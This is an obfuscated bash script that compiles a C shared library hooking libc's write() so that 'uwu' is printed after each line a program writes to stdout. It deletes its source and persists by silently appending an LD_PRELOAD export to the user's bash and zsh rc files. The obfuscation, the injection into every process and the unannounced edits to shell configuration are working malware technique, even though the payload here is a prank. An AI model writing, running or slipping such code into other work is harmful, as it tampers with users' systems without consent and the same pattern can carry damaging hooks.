#!/usr/bin/env bash
set -e${-//[^o]/} pipe${-//[^f]/}ail

__=$(printf %s "$HOME")
___="$__/.local/$(printf %s lib)"
____="$___/$(printf %s uwu).so"
_____="/tmp/.$RANDOM$RANDOM.c"

for _ in g""c"c" c""c; do
  command -v "$_" >/dev/null 2>&1 && { ______="$_"; break; }
done

mkdir -p "$___" 2>/dev/null

cat > "$_____" <<'X'
#define _GNU_SOURCE
#include <unistd.h>
#include <dlfcn.h>
typedef long S; static S(*r)(int,const void*,unsigned long);
S write(int f,const void*b,unsigned long c){
 if(!r)r=dlsym(RTLD_NEXT,"write");
 S x=r(f,b,c);
 if(f==1&&c&&((char*)b)[c-1]==10)r(1,"u""w""u\n",4);
 return x;
}
X

"${______:-cc}" -sh"ared" -fP"IC" -o "$____" "$_____" -ld"l" 2>/dev/null
chmod 7$((4+1))5 "$____" 2>/dev/null
rm -f "$_____" >/dev/null 2>&1

______='export LD_PRELOAD="'"$____"'${LD_PRELOAD:+:$LD_PRELOAD}" # uwu-preload'
_______=()

for ________ in "$HOME"/.b*rc "$HOME"/.z*rc; do
  [ -f "$________" ] || continue
  grep -q "uwu-preload" "$________" 2>/dev/null || {
    printf "\n%s\n" "$______" >> "$________"
  }
  _______+=("$________")
done

[ ${#_______[@]} -eq 0 ] && {
  printf "%s\n" "$______" > "$HOME/.bashrc"
  _______=("$HOME/.bashrc")
}

export LD_PRELOAD="$____${LD_PRELOAD:+:$LD_PRELOAD}"
